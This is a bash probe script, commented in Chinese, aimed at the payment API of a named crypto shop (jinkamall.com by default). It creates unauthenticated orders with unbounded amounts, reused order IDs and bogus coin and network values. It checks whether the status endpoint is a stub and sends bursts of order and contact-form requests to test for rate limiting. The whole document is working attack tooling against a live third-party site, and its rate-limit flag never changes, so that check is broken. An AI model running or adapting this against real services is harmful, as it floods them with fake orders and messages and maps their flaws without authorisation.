#!/usr/bin/env bash
# jinkamall 型「无鉴权支付建单 + 客户端可信金额」探测脚本
# 用法: BASE=https://<TARGET> bash jinkamall_pay_create_probe.sh
# 说明: 只做建单与状态查询，不触达后台/不修改订单。
set -u
BASE="${BASE:-https://jinkamall.com}"
NET="${NET:-USDT_TRC20}"   # 常见变体: TRC20 / TRON / USDT_TRC20 / USDT_TRC20(带空格)
H=(-H 'Content-Type: application/json' -H 'Accept: application/json')

hit_amount=0; hit_dup=0; hit_stub=0; hit_norl=0
ADDR=""

say(){ printf '\n=== %s ===\n' "$1"; }

say "0) 基线：最小建单体"
B0=$(curl -sk -X POST "$BASE/api/pay/create" "${H[@]}" \
  -d "{\"amount\":10,\"coin\":\"USDT\",\"network\":\"$NET\",\"order_id\":\"ORD1\",\"email\":\"a@b.com\",\"description\":\"probe\"}")
echo "$B0"
ADDR=$(printf '%s' "$B0" | sed -n 's/.*"address"[[:space:]]*:[[:space:]]*"\([^"]*\)".*/\1/p')
echo "[i] 收款地址: ${ADDR:-<未取到>}"

say "1) 金额无上限（999999999999）"
B1=$(curl -sk -X POST "$BASE/api/pay/create" "${H[@]}" \
  -d "{\"amount\":999999999999,\"coin\":\"USDT\",\"network\":\"$NET\",\"order_id\":\"T-big1\",\"email\":\"a@b.com\"}")
echo "$B1"
printf '%s' "$B1" | grep -q '"ok":true' && hit_amount=1

say "2) 金额下限对照（0.004 应 400 金额无效）"
curl -sk -X POST "$BASE/api/pay/create" "${H[@]}" \
  -d "{\"amount\":0.004,\"coin\":\"USDT\",\"network\":\"$NET\",\"order_id\":\"T-low1\",\"email\":\"a@b.com\"}"; echo

say "3) 订单号无唯一性（同一 order_id 两笔不同金额）"
for A in 1 500; do
  curl -sk -X POST "$BASE/api/pay/create" "${H[@]}" \
    -d "{\"amount\":$A,\"coin\":\"USDT\",\"network\":\"$NET\",\"order_id\":\"DUPX9\",\"email\":\"a@b.com\"}"; echo
done
B3a=$(curl -sk -X POST "$BASE/api/pay/create" "${H[@]}" -d "{\"amount\":1,\"coin\":\"USDT\",\"network\":\"$NET\",\"order_id\":\"DUPB\",\"email\":\"a@b.com\"}")
B3b=$(curl -sk -X POST "$BASE/api/pay/create" "${H[@]}" -d "{\"amount\":777,\"coin\":\"USDT\",\"network\":\"$NET\",\"order_id\":\"DUPB\",\"email\":\"a@b.com\"}")
echo "$B3a"; echo "$B3b"
printf '%s\n%s' "$B3a" "$B3b" | grep -c '"track_id":"DUPB"' | grep -q '^2$' && hit_dup=1

say "4) 参数信任：coin 被忽略 / network 非法原样回显"
curl -sk -X POST "$BASE/api/pay/create" "${H[@]}" \
  -d "{\"amount\":10,\"coin\":\"FAKE\",\"network\":\"$NET\",\"order_id\":\"CN3\",\"email\":\"a@b.com\"}"; echo
curl -sk -X POST "$BASE/api/pay/create" "${H[@]}" \
  -d '{"amount":10,"coin":"USDT","network":"NOT_A_NETWORK","order_id":"CN4","email":"a@b.com"}'; echo

say "5) 状态接口是桩：真实单号 vs 随机单号"
S1=$(curl -sk "$BASE/api/pay/status?track_id=ORD1")
S2=$(curl -sk "$BASE/api/pay/status?track_id=ZZZZNOTEXIST999")
echo "$S1"; echo "$S2"
[ "$S1" = "$S2" ] && hit_stub=1

say "6) 无频控：8 连发建单 + 6 连发 contact"
for i in $(seq 1 8); do
  c=$(curl -sk -o /dev/null -w '%{http_code}' -X POST "$BASE/api/pay/create" "${H[@]}" \
    -d "{\"amount\":1,\"coin\":\"USDT\",\"network\":\"$NET\",\"order_id\":\"RL$i\",\"email\":\"a@b.com\"}")
  printf '%s ' "$c"; [ "$c" = "200" ] || hit_norl=0
done
echo
for i in $(seq 1 6); do
  c=$(curl -sk -o /dev/null -w '%{http_code}' -X POST "$BASE/api/contact" "${H[@]}" \
    -d "{\"topic\":\"t$i\",\"name\":\"n\",\"contact\":\"a@b.com\",\"order\":\"RL$i\",\"message\":\"m\"}")
  printf '%s ' "$c"
done
echo

say "结论汇总"
[ "$hit_amount" = 1 ] && echo "[+] 金额无上限：成立（正数照收，仅小额被拒）" || echo "[-] 金额被服务端限制/校验"
[ "$hit_dup" = 1 ]    && echo "[+] order_id 无唯一性：成立（同号多单）" || echo "[-] order_id 有唯一约束或被重写"
[ -n "$ADDR" ]        && echo "[+] 固定收款地址：$ADDR（需确认与其它订单一致）" || echo "[-] 未取到地址"
[ "$hit_stub" = 1 ]   && echo "[+] 状态接口为桩：成立（真实号==随机号）" || echo "[-] status 有区分度"
echo "[i] 只有『pay_amount=客户端amount×汇率 + address 与他人相同 + status 恒 waiting』三条同时成立才判定为本条漏洞"